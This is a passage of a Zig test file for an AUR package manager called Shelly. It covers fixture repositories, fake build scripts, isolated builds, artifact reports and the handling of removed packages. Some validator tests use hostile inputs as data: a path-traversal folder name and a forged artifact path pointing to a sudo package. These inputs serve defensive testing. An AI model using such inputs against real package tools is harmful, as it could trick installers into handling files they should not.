    dependency: ?[]const u8,
) !void {
    const remote_name = try std.fmt.allocPrint(allocator, "{s}.git", .{package_name});
    defer allocator.free(remote_name);
    const remote = try std.fs.path.join(allocator, &.{ remote_root, remote_name });
    defer allocator.free(remote);
    try std.Io.Dir.cwd().createDirPath(io, remote);

    const pkgbuild_path = try std.fs.path.join(allocator, &.{ remote, "PKGBUILD" });
    defer allocator.free(pkgbuild_path);
    const depends = if (dependency) |name|
        try std.fmt.allocPrint(allocator, "depends=('{s}')\n", .{name})
    else
        try allocator.dupe(u8, "");
    defer allocator.free(depends);
    const pkgbuild = try std.fmt.allocPrint(
        allocator,
        "pkgname={s}\npkgver=1\npkgrel=1\narch=('any')\n{s}package() {{ :; }}\n",
        .{ package_name, depends },
    );
    defer allocator.free(pkgbuild);
    try writeFixtureFile(io, pkgbuild_path, pkgbuild, false);

    const srcinfo_path = try std.fs.path.join(allocator, &.{ remote, ".SRCINFO" });
    defer allocator.free(srcinfo_path);
    const srcinfo_depends = if (dependency) |name|
        try std.fmt.allocPrint(allocator, "\tdepends = {s}\n", .{name})
    else
        try allocator.dupe(u8, "");
    defer allocator.free(srcinfo_depends);
    const srcinfo_content = try std.fmt.allocPrint(
        allocator,
        "pkgbase = {s}\n\tpkgver = 1\n\tpkgrel = 1\n\tarch = any\n{s}pkgname = {s}\n",
        .{ package_name, srcinfo_depends, package_name },
    );
    defer allocator.free(srcinfo_content);
    try writeFixtureFile(io, srcinfo_path, srcinfo_content, false);

    try runFixtureCommand(allocator, io, &.{ "git", "init" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.email", "shelly-tests@example.invalid" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.name", "Shelly Tests" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD", ".SRCINFO" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "fixture" }, remote);
}

fn createSplitAurFixtureRepository(
    allocator: std.mem.Allocator,
    io: std.Io,
    remote_root: []const u8,
    package_base: []const u8,
    package_names: []const []const u8,
) !void {
    const remote_name = try std.fmt.allocPrint(allocator, "{s}.git", .{package_base});
    defer allocator.free(remote_name);
    const remote = try std.fs.path.join(allocator, &.{ remote_root, remote_name });
    defer allocator.free(remote);
    try std.Io.Dir.cwd().createDirPath(io, remote);

    var pkgbuild = std.Io.Writer.Allocating.init(allocator);
    defer pkgbuild.deinit();
    try pkgbuild.writer.writeAll("pkgname=(");
    for (package_names) |name| try pkgbuild.writer.print("'{s}' ", .{name});
    try pkgbuild.writer.writeAll(")\npkgver=1\npkgrel=1\narch=('any')\n");
    for (package_names) |name|
        try pkgbuild.writer.print("package_{s}() {{ :; }}\n", .{name});
    const pkgbuild_path = try std.fs.path.join(allocator, &.{ remote, "PKGBUILD" });
    defer allocator.free(pkgbuild_path);
    try writeFixtureFile(io, pkgbuild_path, pkgbuild.writer.buffered(), false);

    var srcinfo_content = std.Io.Writer.Allocating.init(allocator);
    defer srcinfo_content.deinit();
    try srcinfo_content.writer.print(
        "pkgbase = {s}\n\tpkgver = 1\n\tpkgrel = 1\n\tarch = any\n",
        .{package_base},
    );
    for (package_names) |name| try srcinfo_content.writer.print("pkgname = {s}\n", .{name});
    const srcinfo_path = try std.fs.path.join(allocator, &.{ remote, ".SRCINFO" });
    defer allocator.free(srcinfo_path);
    try writeFixtureFile(io, srcinfo_path, srcinfo_content.writer.buffered(), false);

    try runFixtureCommand(allocator, io, &.{ "git", "init" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.email", "shelly-tests@example.invalid" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.name", "Shelly Tests" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD", ".SRCINFO" }, remote);
    try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "fixture" }, remote);
}

/// Directory layout shared by manager-level AUR fixture tests: a Git remote
/// root, the Shelly cache root, and an isolated libalpm root/database pair.
const AurManagerFixturePaths = struct {
    temporary: std.testing.TmpDir,
    environ: std.process.Environ,
    root: [:0]const u8,
    remote_root: []const u8,
    cache_root: []const u8,
    config_path: []const u8,
    shellybuild_system_path: []const u8,
    shellybuild_user_path: []const u8,

    fn deinit(self: *AurManagerFixturePaths, allocator: std.mem.Allocator) void {
        self.environ.block.deinit(allocator);
        allocator.free(self.root);
        allocator.free(self.remote_root);
        allocator.free(self.cache_root);
        allocator.free(self.config_path);
        allocator.free(self.shellybuild_system_path);
        allocator.free(self.shellybuild_user_path);
        self.temporary.cleanup();
    }
};

fn createAurManagerFixturePaths(allocator: std.mem.Allocator, io: std.Io) !AurManagerFixturePaths {
    var temporary = std.testing.tmpDir(.{});
    errdefer temporary.cleanup();
    const root = try temporary.dir.realPathFileAlloc(io, ".", allocator);
    errdefer allocator.free(root);
    const remote_root = try std.fs.path.join(allocator, &.{ root, "remotes" });
    errdefer allocator.free(remote_root);
    const cache_root = try std.fs.path.join(allocator, &.{ root, "cache" });
    errdefer allocator.free(cache_root);
    const alpm_root = try std.fs.path.join(allocator, &.{ root, "alpm-root" });
    defer allocator.free(alpm_root);
    const db_path = try std.fs.path.join(allocator, &.{ root, "db" });
    defer allocator.free(db_path);
    const package_cache = try std.fs.path.join(allocator, &.{ root, "packages" });
    defer allocator.free(package_cache);
    const config_path = try std.fs.path.join(allocator, &.{ root, "pacman.conf" });
    errdefer allocator.free(config_path);
    const shellybuild_system_path = try std.fs.path.join(allocator, &.{ root, "missing-system.conf" });
    errdefer allocator.free(shellybuild_system_path);
    const shellybuild_user_path = try std.fs.path.join(allocator, &.{ root, "missing-user.conf" });
    errdefer allocator.free(shellybuild_user_path);
    try std.Io.Dir.cwd().createDirPath(io, remote_root);
    try std.Io.Dir.cwd().createDirPath(io, cache_root);
    try std.Io.Dir.cwd().createDirPath(io, alpm_root);
    try std.Io.Dir.cwd().createDirPath(io, db_path);
    try std.Io.Dir.cwd().createDirPath(io, package_cache);
    const config = try std.fmt.allocPrint(
        allocator,
        "[options]\nArchitecture = auto\nSigLevel = Never\nRootDir = {s}\nDBPath = {s}\nCacheDir = {s}\nLogFile = {s}/transaction.log\n",
        .{ alpm_root, db_path, package_cache, root },
    );
    defer allocator.free(config);
    try writeFixtureFile(io, config_path, config, false);

    var environment = std.process.Environ.Map.init(allocator);
    defer environment.deinit();
    try environment.put("HOME", root);
    try environment.put("XDG_CACHE_HOME", cache_root);
    try environment.put("XDG_DATA_HOME", root);
    try environment.put("PATH", "/usr/bin:/bin");
    const environ: std.process.Environ = .{
        .block = try environment.createPosixBlock(allocator, .{}),
    };
    errdefer environ.block.deinit(allocator);

    return .{
        .temporary = temporary,
        .environ = environ,
        .root = root,
        .remote_root = remote_root,
        .cache_root = cache_root,
        .config_path = config_path,
        .shellybuild_system_path = shellybuild_system_path,
        .shellybuild_user_path = shellybuild_user_path,
    };
}

fn initFixtureAurManager(
    allocator: std.mem.Allocator,
    paths: *const AurManagerFixturePaths,
    git_base_url: []const u8,
) !*Manager {
    return Manager.init(allocator, paths.environ, .{
        .config_path = paths.config_path,
        .cache_root = paths.cache_root,
        .aur_git_base_url = git_base_url,
        .shellybuild_configuration_paths = .{
            .system = paths.shellybuild_system_path,
            .user = paths.shellybuild_user_path,
        },
    });
}

test "AUR isolated builds execute the coordinator and propagate failure without a host build" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    try createAurFixtureRepository(allocator, io, paths.remote_root, "demo", null);
    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();
    _ = try manager.cachePkgbase("demo", "demo");
    const Approval = struct {
        fn answer(_: ?*anyopaque, _: PkgbuildDiffRequest) bool {
            return true;
        }
    };
    manager.setPkgbuildApprovalHandler(.{ .function = Approval.answer });
    var prepared = try manager.preparePackageForBuild("demo", null);
    defer prepared.deinit(allocator);
    const command_path = try std.fs.path.join(allocator, &.{ paths.root, "fake-coordinator" });
    defer allocator.free(command_path);
    try writeFixtureFile(io, command_path,
        \\#!/bin/sh
        \\printf '%s\n' "$@" > coordinator.args
        \\exit 37
        \\
    , true);
    manager.use_isolated = true;
    manager.build_command = try allocator.dupe(u8, command_path);
    try std.testing.expectError(error.BuildFailed, manager.buildPreparedPackage(&prepared, &.{"demo"}, false));
    const args_path = try std.fs.path.join(allocator, &.{ prepared.cache_path, "coordinator.args" });
    defer allocator.free(args_path);
    const args = try std.Io.Dir.cwd().readFileAlloc(io, args_path, allocator, .limited(4096));
    defer allocator.free(args);
    try std.testing.expect(std.mem.startsWith(u8, args, "build\n--isolated\n--sync-deps\n"));
    try std.testing.expect(std.mem.indexOf(u8, args, "--review-digest\n") != null);
    try std.testing.expect(std.mem.indexOf(u8, args, "--coordinator-child") == null);
    try std.testing.expect(std.mem.indexOf(u8, args, "--package-destination\n") != null);
    const config_argument = try std.fmt.allocPrint(allocator, "--config\n{s}\n", .{paths.config_path});
    defer allocator.free(config_argument);
    try std.testing.expect(std.mem.indexOf(u8, args, config_argument) != null);
    const artifacts = try manager.selectBuiltPackageFiles(prepared.cache_path, &.{"demo"});
    defer builder.deinitPaths(allocator, artifacts);
    try std.testing.expectEqual(@as(usize, 0), artifacts.len);
    var dependencies = DependencyCollection.init(allocator);
    // Borrow this test's prepared package; its own defer owns the contents.
    defer dependencies.aur.deinit(allocator);
    try dependencies.aur.append(allocator, .{ .prepared = prepared, .role = .build });
    try std.testing.expectError(error.IsolatedAurDependencyUnsupported, manager.installCollection(&dependencies));
}

test "AUR build preparation removes old builds but keeps package sources" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    try createAurFixtureRepository(allocator, io, paths.remote_root, "demo", null);
    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();
    _ = try manager.cachePkgbase("demo", "demo");
    const Approval = struct {
        fn answer(_: ?*anyopaque, _: PkgbuildDiffRequest) bool {
            return true;
        }
    };
    manager.setPkgbuildApprovalHandler(.{ .function = Approval.answer });
    var prepared = try manager.preparePackageForBuild("demo", null);
    defer prepared.deinit(allocator);
    const cache_path = prepared.cache_path;
    const kept = [_][]const u8{ "demo-1.pkg.tar.zst", "other-1-1-any.pkg.tar.zst" };
    const removed = [_][]const u8{ "demo-1-1-any.pkg.tar.zst", "demo-1-1-any.pkg.tar.zst.sig" };
    for (kept ++ removed) |name| {
        const path = try std.fs.path.join(allocator, &.{ cache_path, name });
        defer allocator.free(path);
        try writeFixtureFile(io, path, "", false);
    }
    try manager.prepareBuildDirectory(cache_path);
    for (kept) |name| {
        const path = try std.fs.path.join(allocator, &.{ cache_path, name });
        defer allocator.free(path);
        try std.Io.Dir.cwd().access(io, path, .{});
    }
    for (removed) |name| {
        const path = try std.fs.path.join(allocator, &.{ cache_path, name });
        defer allocator.free(path);
        try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().access(io, path, .{}));
    }
}

test "AUR builds fail when a requested split package is missing" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    try createAurFixtureRepository(allocator, io, paths.remote_root, "demo", null);
    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();
    _ = try manager.cachePkgbase("demo", "demo");
    const Approval = struct {
        fn answer(_: ?*anyopaque, _: PkgbuildDiffRequest) bool {
            return true;
        }
    };
    manager.setPkgbuildApprovalHandler(.{ .function = Approval.answer });
    var prepared = try manager.preparePackageForBuild("demo", null);
    defer prepared.deinit(allocator);
    const command_path = try std.fs.path.join(allocator, &.{ paths.root, "fake-makepkg" });
    defer allocator.free(command_path);
    try writeFixtureFile(io, command_path, "#!/bin/sh\n: > demo-1-1-any.pkg.tar.zst\n", true);
    manager.makepkg_command = try allocator.dupe(u8, command_path);
    try std.testing.expectError(error.RequestedPackageNotBuilt, manager.buildPreparedPackage(&prepared, &.{ "demo", "demo-docs" }, false));
}

test "AUR command builds install only reported artifacts, not downloaded package sources" {
    // non-isolated command builds run the child as the invoking user, which
    // root without one (as in CI containers) does not have.
    if (std.c.geteuid() == 0) return error.SkipZigTest;
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    try createAurFixtureRepository(allocator, io, paths.remote_root, "demo", null);
    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();
    _ = try manager.cachePkgbase("demo", "demo");
    const Approval = struct {
        fn answer(_: ?*anyopaque, _: PkgbuildDiffRequest) bool {
            return true;
        }
    };
    manager.setPkgbuildApprovalHandler(.{ .function = Approval.answer });
    var prepared = try manager.preparePackageForBuild("demo", null);
    defer prepared.deinit(allocator);
    const command_path = try std.fs.path.join(allocator, &.{ paths.root, "fake-build-child" });
    defer allocator.free(command_path);
    try writeFixtureFile(io, command_path,
        \\#!/bin/sh
        \\set -eu
        \\report=
        \\while [ $# -gt 0 ]; do
        \\  if [ "$1" = --artifact-report ]; then report=$2; fi
        \\  shift
        \\done
        \\: > demo-1-linux-x86_64.pkg.tar.zst
        \\: > demo-1-1-any.pkg.tar.zst
        \\dirname "$report" > report.dir
        \\printf 'demo\t%s/demo-1-1-any.pkg.tar.zst\ndemo-docs\t%s/demo-docs-1-1-any.pkg.tar.zst\n' "$(pwd)" "$(pwd)" > "$report"
        \\
    , true);
    manager.build_command = try allocator.dupe(u8, command_path);
    const artifacts = try manager.buildPreparedPackage(&prepared, &.{"demo"}, false);
    defer package_builder.deinitArtifacts(allocator, artifacts);
    try std.testing.expectEqual(@as(usize, 1), artifacts.len);
    try std.testing.expectEqualStrings("demo", artifacts[0].package_name);
    try std.testing.expect(std.mem.endsWith(u8, artifacts[0].path, "/demo-1-1-any.pkg.tar.zst"));

    const report_dir_path = try std.fs.path.join(allocator, &.{ prepared.cache_path, "report.dir" });
    defer allocator.free(report_dir_path);
    const report_dir = try std.Io.Dir.cwd().readFileAlloc(io, report_dir_path, allocator, .limited(4096));
    defer allocator.free(report_dir);
    try std.testing.expect(report_dir.len > 1);
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().access(io, std.mem.trimEnd(u8, report_dir, "\n"), .{}));
}

test "AUR artifact report folders accept only mktemp's folder" {
    try std.testing.expect(isArtifactReportDirectory("/tmp/shelly-aur-artifacts.aB3dE5gH7j"));
    try std.testing.expect(!isArtifactReportDirectory("/"));
    try std.testing.expect(!isArtifactReportDirectory("/home/demo"));
    try std.testing.expect(!isArtifactReportDirectory("/tmp/shelly-aur-artifacts."));
    try std.testing.expect(!isArtifactReportDirectory("/tmp/shelly-aur-artifacts.aB3dE5gH7"));
    try std.testing.expect(!isArtifactReportDirectory("/tmp/shelly-aur-artifacts.aB3dE5gH7jk"));
    try std.testing.expect(!isArtifactReportDirectory("/tmp/shelly-aur-artifacts./../../hom"));
    try std.testing.expect(!isArtifactReportDirectory("/tmp/shelly-aur-artifacts.aB3dE5gH7j/x"));
}

test "AUR artifact reports keep requested members and reject malformed lines" {
    const allocator = std.testing.allocator;
    const artifacts = try artifactsFromReport(allocator, "demo\t/cache/demo-1-1-any.pkg.tar.zst\ndemo-docs\t/cache/demo-docs-1-1-any.pkg.tar.zst\n", &.{"demo-docs"});
    defer package_builder.deinitArtifacts(allocator, artifacts);
    try std.testing.expectEqual(@as(usize, 1), artifacts.len);
    try std.testing.expectEqualStrings("demo-docs", artifacts[0].package_name);
    try std.testing.expectEqualStrings("/cache/demo-docs-1-1-any.pkg.tar.zst", artifacts[0].path);
    try std.testing.expectError(error.InvalidArtifactReport, artifactsFromReport(allocator, "demo /cache/demo.pkg.tar.zst\n", &.{"demo"}));
    try std.testing.expectError(error.InvalidArtifactReport, artifactsFromReport(allocator, "demo\tdemo.pkg.tar.zst\n", &.{"demo"}));
    try std.testing.expectError(error.InvalidArtifactReport, artifactsFromReport(allocator, "demo\t/var/cache/pacman/pkg/sudo-1.9-1-x86_64.pkg.tar.zst\n", &.{"demo"}));
    try std.testing.expectError(error.InvalidArtifactReport, artifactsFromReport(allocator, "demo\t/cache/demo-1.pkg.tar.zst\n", &.{"demo"}));
}

test "AUR isolated dependencies never enter the host transaction" {
    const allocator = std.testing.allocator;
    var paths = try createAurManagerFixturePaths(allocator, std.testing.io);
    defer paths.deinit(allocator);
    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();
    manager.use_isolated = true;
    var collection = DependencyCollection.init(allocator);
    defer collection.deinit();
    // This nonexistent repository package would fail any attempted host install.
    try collection.addRepo("shelly-isolated-build-input", .build);
    try manager.installCollection(&collection);
    try std.testing.expect(!manager.alpm.is_package_installed("shelly-isolated-build-input"));
    try std.testing.expectError(error.IsolatedDependencyOnlyUnsupported, manager.installDependenciesOnly("demo", true));
}

test "AUR isolated requires a native coordinator and rejects configured signing" {
    const allocator = std.testing.allocator;
    try std.testing.expectError(error.IsolatedBuildCommandRequired, Manager.init(allocator, std.testing.environ, .{ .use_isolated = true }));
    try std.testing.expectError(error.ConflictingBuildModes, Manager.init(allocator, std.testing.environ, .{ .use_isolated = true, .use_chroot = true }));
    try std.testing.expectError(error.ConflictingBuildModes, Manager.init(allocator, std.testing.environ, .{ .use_isolated = true, .makepkg_command = "/bin/false" }));
    var paths = try createAurManagerFixturePaths(allocator, std.testing.io);
    defer paths.deinit(allocator);
    try writeFixtureFile(std.testing.io, paths.shellybuild_user_path, "[package]\nsign = true\n", false);
    const options: InitOptions = .{
        .config_path = paths.config_path,
        .cache_root = paths.cache_root,
        .aur_git_base_url = paths.remote_root,
        .use_isolated = true,
        .build_command = "/bin/false",
        .shellybuild_configuration_paths = .{ .system = paths.shellybuild_system_path, .user = paths.shellybuild_user_path },
    };
    try std.testing.expectError(error.IsolatedSigningUnsupported, Manager.init(allocator, paths.environ, options));
    var unsigned_options = options;
    unsigned_options.sign = false;
    const manager = try Manager.init(allocator, paths.environ, unsigned_options);
    defer manager.deinit();
    try std.testing.expect(manager.use_isolated);
    try std.testing.expect(!manager.sign);
}

test "AUR availability rejects removed packages before touching cached checkouts" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    try createAurFixtureRepository(allocator, io, paths.remote_root, "removed", null);
    const remote = try endpoints.gitRemoteUrl(allocator, paths.remote_root, "removed");
    defer allocator.free(remote);
    const checkout = try std.fs.path.join(allocator, &.{ paths.cache_root, "removed" });
    defer allocator.free(checkout);
    try runFixtureCommand(allocator, io, &.{ "git", "clone", remote, checkout }, null);
    const pkgbuild_path = try std.fs.path.join(allocator, &.{ checkout, "PKGBUILD" });
    defer allocator.free(pkgbuild_path);
    // A checkout must survive rejection byte-for-byte, including local edits.
    const sentinel = "do not evaluate or replace this cached recipe\n";
    try writeFixtureFile(io, pkgbuild_path, sentinel, false);

    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();
    var service = rpc.TestService{};
    service.install(&manager.aur_client);
    var context = operation_api.OperationContext.init(allocator, io);
    defer context.deinit();
    manager.setOperationContext(&context);
    defer manager.setOperationContext(null);
    const Capture = struct {
        lookup_failures: usize = 0,
        forbidden_stages: usize = 0,
        fn handle(data: ?*anyopaque, event: operation_api.Event) void {
            const self: *@This() = @ptrCast(@alignCast(data.?));
            switch (event) {
                .failure => |failure| {
                    if (failure.err == error.AurPackageNotFound and
                        std.mem.eql(u8, failure.domain orelse "", "preparation") and
                        std.mem.indexOf(u8, failure.message, "removed is not available") != null)
                        self.lookup_failures += 1;
                },
                .progress => |progress| {
                    const stage = progress.update.stage orelse return;
                    if (std.mem.eql(u8, stage, "aur_download_done") or
                        std.mem.eql(u8, stage, "aur_build_start") or
                        std.mem.eql(u8, stage, "aur_install_start")) self.forbidden_stages += 1;
                },
                else => {},
            }
        }
    };
    var capture = Capture{};
    const subscription = try context.subscribe(.{ .function = Capture.handle, .data = &capture });
    defer _ = context.unsubscribe(subscription);
    try std.testing.expectError(error.BuildFailed, manager.installPackages(&.{"removed"}));
    try std.testing.expectError(error.AurPackageNotFound, manager.installPackageVersion("removed", "HEAD"));
    try std.testing.expectError(error.AurPackageNotFound, manager.installDependenciesOnly("removed", true));
    try std.testing.expectEqual(@as(usize, 3), capture.lookup_failures);
    try std.testing.expectEqual(@as(usize, 0), capture.forbidden_stages);
    const content = try std.Io.Dir.cwd().readFileAlloc(io, pkgbuild_path, allocator, .limited(4096));
    defer allocator.free(content);
    try std.testing.expectEqualStrings(sentinel, content);
    try std.testing.expect(!manager.alpm.is_package_installed("removed"));

    // Cached identity remains available offline for removal and cleanup.
    service.failure = error.Timeout;
    const calls = service.calls;
    const cached_base = try manager.resolveCachedPkgbase("removed");
    defer allocator.free(cached_base);
    try std.testing.expectEqualStrings("removed", cached_base);
    try std.testing.expectEqual(calls, service.calls);
    try std.testing.expectError(error.AurRpcLookupFailed, manager.preparePackageForBuild("removed", null));
    try std.testing.expectEqual(@as(usize, 0), manager.pkgbase_cache.count());

    // Official AUR lookups obey the same rule despite trusted legacy SRCINFO.
    var official = try initFixtureAurManager(allocator, &paths, endpoints.official_aur_base);
    defer official.deinit();
    service.failure = null;
    service.install(&official.aur_client);
    try std.testing.expectError(error.AurPackageNotFound, official.preparePackageForBuild("removed", null));
    try std.Io.Dir.cwd().deleteTree(io, checkout);
    // Even without a cache, the surviving Git repository must never be cloned.
    try std.testing.expectError(error.AurPackageNotFound, manager.preparePackageForBuild("removed", null));
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().access(io, checkout, .{}));
}

test "AUR availability checks split members and expires at the operation boundary" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    try createSplitAurFixtureRepository(allocator, io, paths.remote_root, "suite", &.{ "demo-cli", "demo-docs" });
    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();
    var service = rpc.TestService{ .packages = &.{.{ .Name = "demo-cli", .PackageBase = "suite" }} };
    service.install(&manager.aur_client);
    var scope = OperationScope.init(manager, .install, "demo-cli");
    scope.attach();
    defer scope.finish(.success);
    var failures: std.ArrayList(Manager.PackageFailure) = .empty;
    defer {
        for (failures.items) |failure| failure.deinit(allocator);
        failures.deinit(allocator);
    }
    var plans = try manager.prepareInstallPlans(&.{ "demo-cli", "demo-docs" }, &failures);
    defer {
        for (plans.items) |*plan| plan.deinit(allocator);
        plans.deinit(allocator);
    }
    try std.testing.expectEqual(@as(usize, 1), plans.items.len);
    try std.testing.expectEqual(@as(usize, 1), plans.items[0].requested_names.items.len);
    try std.testing.expectEqual(@as(usize, 1), failures.items.len);
    try std.testing.expectEqualStrings("demo-docs", failures.items[0].package_name);
    try std.testing.expectEqual(@as(usize, 2), service.calls);
    var nested = OperationScope.init(manager, .download, "demo-cli");
    nested.attach();
    nested.finish(.success);
    try std.testing.expectEqualStrings("suite", try manager.resolvePkgbase("demo-cli"));
    try std.testing.expectEqual(@as(usize, 2), service.calls);
    scope.finish(.success);
    try std.testing.expectEqual(@as(usize, 0), manager.pkgbase_cache.count());
    service.packages = &.{};
    // The previous operation's successful result and split SRCINFO cannot authorize this one.
    try std.testing.expectError(error.BuildFailed, manager.installPackages(&.{"demo-cli"}));
    try std.testing.expectEqual(@as(usize, 3), service.calls);
}

test "AUR availability missing dependencies fail while published providers still resolve" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    try createAurFixtureRepository(allocator, io, paths.remote_root, "implementation", null);
    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();
    var service = rpc.TestService{};
    service.install(&manager.aur_client);
    manager.setPkgbuildApprovalHandler(.{ .function = struct {
        fn accept(_: ?*anyopaque, _: PkgbuildDiffRequest) bool {
            return true;
        }
    }.accept });
    var info = try (pkgbuild_parser.PkgbuildParser{ .allocator = allocator, .io = io }).parser_content(
        "pkgname=parent\npkgver=1\npkgrel=1\narch=('any')\ndepends=('virtual')\npackage() { :; }\n",
        null,
    );
    defer info.deinit(allocator);
    var dependencies = DependencyCollection.init(allocator);
    defer dependencies.deinit();
    var visited = std.StringHashMap(void).init(allocator);
    defer {
        var keys = visited.keyIterator();
        while (keys.next()) |key| allocator.free(key.*);
        visited.deinit();
    }
    try std.testing.expectError(error.AurPackageNotFound, manager.collectDependencyInfoRecursive(&info, &dependencies, &visited));
    try std.testing.expectEqual(@as(usize, 0), dependencies.aur.items.len);
    service.packages = &.{.{ .Name = "implementation", .PackageBase = "implementation" }};
    service.providers = service.packages;
    manager.ignore_packages = &.{"implementation"};
    try std.testing.expectError(
        error.IgnoredDependency,
        manager.collectDependencyInfoRecursive(&info, &dependencies, &visited),
    );
    try std.testing.expectEqual(@as(usize, 0), dependencies.aur.items.len);
    manager.ignore_packages = &.{};
    try manager.collectDependencyInfoRecursive(&info, &dependencies, &visited);
    try std.testing.expectEqual(@as(usize, 1), dependencies.aur.items.len);
    try std.testing.expectEqualStrings("implementation", dependencies.aur.items[0].prepared.package_name);
    try std.testing.expect(!manager.alpm.is_package_installed("implementation"));
}

test "AUR availability diagnostics distinguish missing packages and network errors" {
    const allocator = std.testing.allocator;
    const missing = try formatAvailabilityFailure(allocator, "openrgb", error.AurPackageNotFound, true);
    defer allocator.free(missing);
    try std.testing.expect(std.mem.indexOf(u8, missing, "shelly -Is openrgb") != null);
    const unavailable = try formatAvailabilityFailure(allocator, "openrgb", error.AurPackageNotFound, false);
    defer allocator.free(unavailable);
    try std.testing.expect(std.mem.indexOf(u8, unavailable, "shelly -Is") == null);
    const network = try formatAvailabilityFailure(allocator, "openrgb", error.AurRpcLookupFailed, true);
    defer allocator.free(network);
    try std.testing.expect(std.mem.indexOf(u8, network, "Could not verify") != null);
    try std.testing.expect(std.mem.indexOf(u8, network, "shelly -Is") == null);
}

test "AUR availability excludes removed VCS updates and permits offline removal" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var paths = try createAurManagerFixturePaths(allocator, io);
    defer paths.deinit(allocator);
    try paths.temporary.dir.createDirPath(io, "db/local/removed-git-1-1");
    try paths.temporary.dir.writeFile(io, .{ .sub_path = "db/local/ALPM_DB_VERSION", .data = "9\n" });
    try paths.temporary.dir.writeFile(io, .{
        .sub_path = "db/local/removed-git-1-1/desc",
        .data = "%NAME%\nremoved-git\n\n%VERSION%\n1-1\n\n%DESC%\nfixture\n\n%ARCH%\nany\n\n%REASON%\n0\n\n%VALIDATION%\nnone\n\n",
    });
    try paths.temporary.dir.writeFile(io, .{ .sub_path = "db/local/removed-git-1-1/files", .data = "%FILES%\n\n" });
    try createAurFixtureRepository(allocator, io, paths.remote_root, "removed-git", null);
    const remote = try endpoints.gitRemoteUrl(allocator, paths.remote_root, "removed-git");
    defer allocator.free(remote);
    const checkout = try std.fs.path.join(allocator, &.{ paths.cache_root, "removed-git" });
    defer allocator.free(checkout);
    try runFixtureCommand(allocator, io, &.{ "git", "clone", remote, checkout }, null);

    var manager = try initFixtureAurManager(allocator, &paths, paths.remote_root);
    defer manager.deinit();
    manager.alpm.disable_transaction_hooks();
    var context = operation_api.OperationContext.init(allocator, io);
    defer context.deinit();
    context.setQuestionHandler(.{ .function = struct {
        fn accept(_: ?*anyopaque, _: operation_api.Question) operation_api.QuestionResponse {
            return .accepted;
        }
    }.accept });
    manager.setOperationContext(&context);
    defer manager.setOperationContext(null);
    var service = rpc.TestService{};
    service.install(&manager.aur_client);
    try std.testing.expect(manager.alpm.is_package_installed("removed-git"));
    const source = try std.fmt.allocPrint(allocator, "git+file://{s}", .{remote});
    defer allocator.free(source);
    var entry = (try vcs.parseSource(allocator, source, null)).?;
    defer entry.deinit(allocator);
    allocator.free(entry.commit_sha);
    entry.commit_sha = try allocator.dupe(u8, "0000000000000000000000000000000000000000");
    try manager.vcs_store.set("removed-git", &.{entry});
    const updates = try manager.getPackagesNeedingUpdate(true);
    defer {
        for (updates) |*update| update.deinit(allocator);
        allocator.free(updates);
    }
    try std.testing.expectEqual(@as(usize, 0), updates.len);
    try std.testing.expectEqual(@as(usize, 1), service.calls);

    service.failure = error.Timeout;
    try manager.removePackages(&.{"removed-git"}, .{}, false);
    try std.testing.expect(!manager.alpm.is_package_installed("removed-git"));
    try std.testing.expectEqual(@as(usize, 1), service.calls);
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().access(io, checkout, .{}));
}

fn fixtureVcsStorePath(allocator: std.mem.Allocator, root: []const u8) ![]u8 {
    return std.fs.path.join(allocator, &.{ root, "Shelly", "vcs.json" });
}

fn readFixtureVcsSha(allocator: std.mem.Allocator, io: std.Io, root: []const u8, name: []const u8) ![]u8 {
    const path = try fixtureVcsStorePath(allocator, root);
    defer allocator.free(path);
    var store = vcs.Store.init(allocator);
    defer store.deinit();
    try store.loadFile(io, path);
    const entries = store.get(name);
    if (entries.len == 0) return error.MissingVcsEntry;
    return try allocator.dupe(u8, entries[0].commit_sha);
}

fn setFixtureVcsSha(manager: *Manager, name: []const u8, source: []const u8, sha: []const u8) !void {
    var entry = (try vcs.parseSource(manager.allocator, source, null)).?;
    defer entry.deinit(manager.allocator);
    manager.allocator.free(entry.commit_sha);
    entry.commit_sha = try manager.allocator.dupe(u8, sha);
    try manager.vcs_store.set(name, &.{entry});
    try manager.markVcsUpsert(name);
    try manager.saveVcsStore();
}

test "AUR read-only VCS check cannot revert a concurrent upgrade" {
